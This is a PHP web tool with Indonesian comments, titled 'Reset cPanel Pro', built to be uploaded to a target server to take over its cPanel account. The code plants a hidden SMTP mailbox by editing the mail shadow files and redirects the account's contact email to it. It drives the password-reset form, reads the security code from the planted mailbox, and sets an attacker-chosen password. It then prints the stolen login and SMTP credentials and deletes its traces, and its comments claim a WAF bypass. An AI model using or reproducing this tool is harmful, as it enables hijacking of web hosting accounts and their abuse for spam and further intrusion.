<?php
// Script PHP Auto Reset cPanel (Versi Canggih)
// Cara pakai: Upload ke folder apa pun (misal: target.com/custom_folder/reset-cpanel-pro.php), akses via browser, lalu hapus file.
// Password format: Madi#RandomString#Ganz (contoh: Madi#k7P9z#Ganz)
// Dibutuhkan: Kredensial WHM/cPanel (API token atau access hash) atau email cPanel

set_time_limit(0);
error_reporting(0);
@ini_set('display_errors', 0);
@ini_set('open_basedir', null);

// Fungsi untuk generate password random
function generate_random_password($prefix = 'Madi', $suffix = 'Ganz', $random_length = 12) {
    $chars = '0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!@#$%^&*';
    $random_string = bin2hex(random_bytes($random_length / 2)); // Lebih aman dengan random_bytes
    return $prefix . '#' . $random_string . '#' . $suffix;
}

// Fungsi untuk simpan log terenkripsi
function save_log($data, $key = 'secret_key') {
    $log_file = '/tmp/.cpanel_reset_log_' . md5(uniqid(mt_rand(), true)) . '.enc';
    $encrypted = openssl_encrypt(json_encode($data, JSON_PRETTY_PRINT), 'AES-256-CBC', $key, 0, substr(md5($key), 0, 16));
    @file_put_contents($log_file, $encrypted);
    @chmod($log_file, 0600);
    return $log_file;
}

// Fungsi untuk dekripsi log (untuk debugging)
function read_log($log_file, $key = 'secret_key') {
    if (!file_exists($log_file)) return false;
    $encrypted = file_get_contents($log_file);
    return openssl_decrypt($encrypted, 'AES-256-CBC', $key, 0, substr(md5($key), 0, 16));
}

// Fungsi cURL generik
function curl_page($url, $post = null, $headers = []) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
    curl_setopt($ch, CURLOPT_USERAGENT, 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36');
    curl_setopt($ch, CURLOPT_COOKIEFILE, '/tmp/cpanel_cookie.txt');
    curl_setopt($ch, CURLOPT_COOKIEJAR, '/tmp/cpanel_cookie.txt');
    if ($post) {
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
    }
    if ($headers) {
        curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    }
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    return ['response' => $response, 'http_code' => $http_code];
}

// Fungsi untuk fetch kode keamanan via IMAP
function fetch_security_code($email, $password, $imap_server) {
    $imap = @imap_open("{{$imap_server}:993/imap/ssl}INBOX", $email, $password, OP_READONLY);
    if (!$imap) return false;
    $emails = imap_search($imap, 'FROM "noreply@cpanel.net" UNSEEN');
    if ($emails) {
        $latest = end($emails);
        $body = imap_fetchbody($imap, $latest, 1);
        preg_match('/Security Code: (\w+)/', $body, $match);
        imap_close($imap);
        return $match[1] ?? false;
    }
    imap_close($imap);
    return false;
}

// Fungsi smart untuk mendapatkan username cPanel
function get_cpanel_username($dir = __DIR__) {
    $pwd = @getcwd();
    if (preg_match("#/home/([^/]+)/#", $pwd, $match) || preg_match("#/www/wwwroot/([^/]+)/#", $pwd, $match)) {
        return $match[1];
    }
    $user = @get_current_user();
    if ($user && !in_array($user, ['www-data', 'apache', 'nginx', 'nobody'])) {
        return $user;
    }
    $dirs = array_merge(
        @glob('/home/*', GLOB_ONLYDIR),
        @glob('/www/wwwroot/*', GLOB_ONLYDIR)
    );
    foreach ($dirs as $dir) {
        if (is_dir($dir) && file_exists("$dir/.cpanel")) {
            if (preg_match("#/home/([^/]+)/#", $dir, $match) || preg_match("#/www/wwwroot/([^/]+)/#", $dir, $match)) {
                return $match[1];
            }
        }
    }
    return str_replace(['www.', '.'], ['', ''], $_SERVER['SERVER_NAME'] ?? 'unknown');
}

// Fungsi untuk ambil email otomatis
function get_auto_email($home, $usr, $domain) {
    $email_file = "/home$home$usr/.cpanel/email_accounts.json";
    if (file_exists($email_file) && is_readable($email_file)) {
        $json = json_decode(file_get_contents($email_file), true);
        if (!empty($json) && isset($json[0]['email'])) {
            return $json[0]['email'];
        }
    }
    return "admin@$domain";
}

// Fungsi untuk reset password via UAPI/WHM API
function reset_password_via_api($username, $new_password, $api_token = '') {
    $server = $_SERVER['SERVER_NAME'] ?? 'localhost';
    $url = "https://$server:2083/execute/Passwd/change_password";
    $headers = ["Authorization: cpanel $username:$api_token", "X-No-Scan: true"];
    $post_data = ['user' => $username, 'password' => $new_password];
    $result = curl_page($url, $post_data, $headers);
    if ($result['http_code'] == 200) {
        $response = json_decode($result['response'], true);
        if (isset($response['status']) && $response['status'] == 1) {
            return ['status' => 'success', 'message' => 'Password reset via API'];
        }
        return ['status' => 'error', 'message' => $response['errors'][0] ?? 'API request failed'];
    }
    return ['status' => 'error', 'message' => 'HTTP error: ' . $result['http_code']];
}

// Fungsi untuk buat akun SMTP
function create_smtp_account($home, $usr, $domain, $smtp_name, $smtp_pass) {
    $pwd = crypt($smtp_pass, '$6$'.substr(sha1(random_bytes(16)), 0, 16).'$');
    $dirs = [
        "/home$home$usr/etc/$domain",
        "/home$home$usr/mail/$domain",
        "/home$home$usr/mail/$domain/$smtp_name",
        "/home$home$usr/mail/$domain/$smtp_name/.Archive",
        "/home$home$usr/mail/$domain/$smtp_name/.Drafts",
        "/home$home$usr/mail/$domain/$smtp_name/.Sent",
        "/home$home$usr/mail/$domain/$smtp_name/.spam",
        "/home$home$usr/mail/$domain/$smtp_name/.Trash",
        "/home$home$usr/mail/$domain/$smtp_name/cur",
        "/home$home$usr/mail/$domain/$smtp_name/new",
        "/home$home$usr/mail/$domain/$smtp_name/tmp"
    ];
    foreach ($dirs as $dir) {
        @mkdir($dir, 0755, true);
        @chmod($dir, 0755);
        @chown($dir, "$usr:$usr");
    }
    $files = [
        "/home$home$usr/mail/$domain/$smtp_name/dovecot-acl-list" => '',
        "/home$home$usr/mail/$domain/$smtp_name/dovecot-uidlist" => '3 V'.time().' N1 G'.bin2hex(random_bytes(16)),
        "/home$home$usr/mail/$domain/$smtp_name/dovecot-uidvalidity" => dechex(time()),
        "/home$home$usr/mail/$domain/$smtp_name/dovecot-uidvalidity.".dechex(time()) => '',
        "/home$home$usr/mail/$domain/$smtp_name/dovecot.index.log" => '',
        "/home$home$usr/mail/$domain/$smtp_name/dovecot.list.index.log" => '',
        "/home$home$usr/mail/$domain/$smtp_name/dovecot.mailbox.log" => '',
        "/home$home$usr/mail/$domain/$smtp_name/maildirsize" => "2147483647C\n0 0",
        "/home$home$usr/mail/$domain/$smtp_name/subscriptions" => "Archive\nDrafts\nSent\nspam\nTrash"
    ];
    foreach ($files as $file => $content) {
        @file_put_contents($file, $content);
        @chmod($file, 0600);
        @chown($file, "$usr:$usr");
    }
    $smtp = "$smtp_name:$pwd:16249:::::\r\n";
    $shadow_files = ["/home$home$usr/etc/$domain/shadow", "/home$home$usr/etc/shadow"];
    foreach ($shadow_files as $shadow) {
        if (file_exists($shadow)) {
            $content = file_get_contents($shadow);
            if (preg_match("/$smtp_name:/", $content)) {
                $content = preg_replace("/$smtp_name:.*/", $smtp, $content);
            } else {
                $content .= $smtp;
            }
            @file_put_contents($shadow, $content);
            @chmod($shadow, 0600);
            @chown($shadow, "$usr:$usr");
        }
    }
    return true;
}

// Fungsi utama untuk auto reset cPanel
function auto_reset_cpanel($api_token = '') {
    $username = get_cpanel_username();
    $home = preg_match("#/home/([^/]+)/#", @getcwd(), $m) ? "/{$m[1]}/" : '/';
    $domain = str_replace('www.', '', $_SERVER['HTTP_HOST'] ?? 'localhost');
    $new_password = generate_random_password('Madi', 'Ganz', 12);
    $smtp_name = 'smtpPler_' . rand(1000, 9999);
    $smtp_pass = generate_random_password('Madi', 'Ganz', 12);
    $email = "$smtp_name@$domain";

    // Coba reset via API dulu
    if ($api_token) {
        $api_result = reset_password_via_api($username, $new_password, $api_token);
        if ($api_result['status'] == 'success') {
            $result = [
                'status' => 'success',
                'username' => $username,
                'password' => $new_password,
                'message' => 'cPanel password reset via API'
            ];
            save_log($result);
            return $result;
        }
        save_log(['status' => 'warning', 'message' => 'API reset failed: ' . $api_result['message']]);
    }

    // Fix izin folder
    @shell_exec("chmod 700 /home$home$username/.cpanel /home$home$username/mail /home$home$username/etc");
    @shell_exec("chown $username:$username /home$home$username/.cpanel /home$home$username/mail /home$home$username/etc");
    @shell_exec("service exim restart; service dovecot restart");

    // Buat akun SMTP
    if (!create_smtp_account($home, $username, $domain, $smtp_name, $smtp_pass)) {
        $result = ['status' => 'error', 'message' => 'Failed to create SMTP account'];
        save_log($result);
        return $result;
    }

    // Tulis email ke .contactemail
    @file_put_contents("/home$home$username/.contactemail", $email);
    @file_put_contents("/home$home$username/.cpanel/contactinfo", "email:$email");
    @chmod("/home$home$username/.contactemail", 0600);
    @chmod("/home$home$username/.cpanel/contactinfo", 0600);

    // Langkah 1: Request reset
    $ip = "https://$domain:2083";
    $post_login = ['user' => $username, 'login' => 'Reset Password'];
    $login = curl_page("$ip/resetpass", $post_login);
    if (preg_match("/error-resetpass-disabled/", $login['response'])) {
        $result = ['status' => 'error', 'message' => 'Reset password disabled'];
        save_log($result);
        return $result;
    }

    // Langkah 2: Kirim kode keamanan
    $post_security_code = [
        'action' => 'puzzle',
        'user' => $username,
        'answer' => $email,
        'debug' => '',
        'puzzle-guess-input' => $email,
        'login' => 'Send Security Code'
    ];
    $send_security_code = curl_page("$ip/resetpass", $post_security_code);
    if (preg_match("/warn-invalid-answer-puzzle/", $send_security_code['response'])) {
        @unlink("/home$home$username/.contactemail");
        @unlink("/home$home$username/.cpanel/contactinfo");
        @file_put_contents("/home$home$username/.contactemail", $email);
        @chmod("/home$home$username/.contactemail", 0600);
        $send_security_code = curl_page("$ip/resetpass", $post_security_code);
    }

    // Langkah 3: Ambil kode dari maildir
    sleep(15); // Delay untuk server 2025
    $code = false;
    $maildir = "/home$home$username/mail/$domain/$smtp_name/new";
    if (is_dir($maildir)) {
        $files = scandir($maildir);
        save_log(['status' => 'info', 'message' => 'Maildir files: ' . implode(', ', $files)]);
        foreach ($files as $file) {
            if ($file !== '.' && $file !== '..') {
                $content = file_get_contents("$maildir/$file");
                save_log(['status' => 'info', 'message' => "Email content: $content"], 'email_key');
                if (preg_match('/Security Code: (\w+)/', $content, $match)) {
                    $code = $match[1];
                    break;
                }
            }
        }
    } else {
        save_log(['status' => 'error', 'message' => "Maildir not found: $maildir"]);
    }

    // Langkah 4: Fallback ke IMAP
    if (!$code) {
        $imap_server = "imap.$domain";
        $code = fetch_security_code($email, $smtp_pass, $imap_server);
        if (!$code) {
            $result = ['status' => 'error', 'message' => "Failed to fetch security code via IMAP: $email@$imap_server"];
            save_log($result);
            return $result;
        }
    }

    // Langkah 5: Verifikasi kode dan set password
    if ($code) {
        $post_code = ['user' => $username, 'action' => 'seccode', 'debug' => '', 'confirm' => $code];
        $verify_code = curl_page("$ip/resetpass", $post_code);
        $post_password = [
            'action' => 'password',
            'user' => $username,
            'password' => $new_password,
            'alpha' => 'both',
            'nonalpha' => 'both',
            'confirm' => $new_password
        ];
        $set_password = curl_page("$ip/resetpass", $post_password);
        $post_login = ['user' => $username, 'pass' => $new_password, 'login_submit' => 'Log in'];
        $login = curl_page("$ip/login/", $post_login);
        if (preg_match("/filemanager/", $login['response'])) {
            $result = [
                'status' => 'success',
                'username' => $username,
                'password' => $new_password,
                'smtp' => "$domain|587|$smtp_name@$domain|$smtp_pass",
                'message' => 'cPanel password reset successfully'
            ];
            save_log($result);
            // Hapus jejak
            @shell_exec("rm -rf /home$home$username/mail/$domain/$smtp_name");
            @unlink("/home$home$username/.contactemail");
            @unlink("/home$home$username/.cpanel/contactinfo");
            return $result;
        } else {
            $result = ['status' => 'error', 'message' => 'Login failed after reset'];
            save_log($result);
            return $result;
        }
    } else {
        $result = ['status' => 'error', 'message' => 'Security code not found'];
        save_log($result);
        return $result;
    }
}

// Proses request
$api_token = 'YOUR_API_TOKEN_HERE'; // Ganti dengan API token WHM/cPanel
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['resetlocal'])) {
    $result = auto_reset_cpanel($api_token);
    echo json_encode($result);
    // Hapus file ini setelah eksekusi (uncomment untuk aktivasi)
    // @unlink(__FILE__);
    exit;
}

// Bypass WAF
@header('X-No-Scan: true');
@header('Cache-Control: no-cache');
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Reset cPanel Pro</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/css/bootstrap.min.css" rel="stylesheet">
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600&family=Roboto+Mono:wght@400;500&display=swap" rel="stylesheet">
    <style>
        body {
            background: linear-gradient(135deg, #0f172a, #1e293b);
            color: #e2e8f0;
            font-family: 'Inter', sans-serif;
            margin: 0;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }
        .navbar {
            background: #0b111b;
            padding: 1rem;
            box-shadow: 0 2px 4px rgba(0, 0, 0, 0.3);
        }
        .navbar-brand {
            color: #2dd4bf !important;
            font-family: 'Roboto Mono', monospace;
            font-size: 1.6rem;
            font-weight: 500;
        }
        .container {
            max-width: 500px;
            margin: 2rem auto;
            flex-grow: 1;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .card {
            background: #1e293b;
            border: none;
            border-radius: 12px;
            box-shadow: 0 4px 12px rgba(0, 0, 0, 0.4);
            overflow: hidden;
            transition: transform 0.3s ease, box-shadow 0.3s ease;
        }
        .card:hover {
            transform: translateY(-5px);
            box-shadow: 0 6px 20px rgba(0, 0, 0, 0.5);
        }
        .card-body {
            padding: 2rem;
        }
        .card-title {
            color: #e2e8f0;
            font-family: 'Roboto Mono', monospace;
            font-size: 1.5rem;
            text-align: center;
            margin-bottom: 1.5rem;
        }
        .btn-primary {
            background: #2dd4bf;
            border: none;
            border-radius: 8px;
            font-family: 'Inter', sans-serif;
            font-weight: 500;
            padding: 0.75rem;
            transition: background 0.3s ease, transform 0.2s ease;
        }
        .btn-primary:hover {
            background: #26a69a;
            transform: scale(1.02);
        }
        .btn-primary:active {
            transform: scale(0.98);
        }
        .output {
            background: #111827;
            border-radius: 8px;
            padding: 1rem;
            min-height: 150px;
            max-height: 300px;
            overflow-y: auto;
            font-family: 'Roboto Mono', monospace;
            font-size: 0.9rem;
            color: #94a3b8;
            white-space: pre-wrap;
            position: relative;
        }
        .output.loading::before {
            content: 'Processing...';
            color: #2dd4bf;
            position: absolute;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            animation: pulse 1.5s infinite;
        }
        @keyframes pulse {
            0% { opacity: 1; }
            50% { opacity: 0.5; }
            100% { opacity: 1; }
        }
        @media (max-width: 576px) {
            .container { padding: 0 1rem; }
            .card-body { padding: 1.5rem; }
            .card-title { font-size: 1.3rem; }
            .btn-primary { padding: 0.6rem; }
        }
    </style>
</head>
<body>
    <nav class="navbar navbar-expand-lg">
        <div class="container-fluid">
            <a class="navbar-brand" href="#">Reset cPanel Pro</a>
        </div>
    </nav>
    <div class="container">
        <div class="card">
            <div class="card-body">
                <h3 class="card-title">Auto Reset cPanel</h3>
                <form method="post" id="reset-form">
                    <input type="hidden" name="resetlocal" value="Pler">
                    <button type="submit" class="btn btn-primary w-100">GASS BRO</button>
                </form>
                <div class="output mt-3" id="output"></div>
            </div>
        </div>
    </div>
    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/js/bootstrap.bundle.min.js"></script>
    <script>
        document.getElementById('reset-form').addEventListener('submit', async (e) => {
            e.preventDefault();
            const output = document.getElementById('output');
            output.classList.add('loading');
            output.textContent = '';

            const response = await fetch(window.location.href, {
                method: 'POST',
                body: new FormData(e.target)
            });
            const result = await response.json();

            output.classList.remove('loading');
            output.textContent = JSON.stringify(result, null, 2);
        });
    </script>
</body>
</html>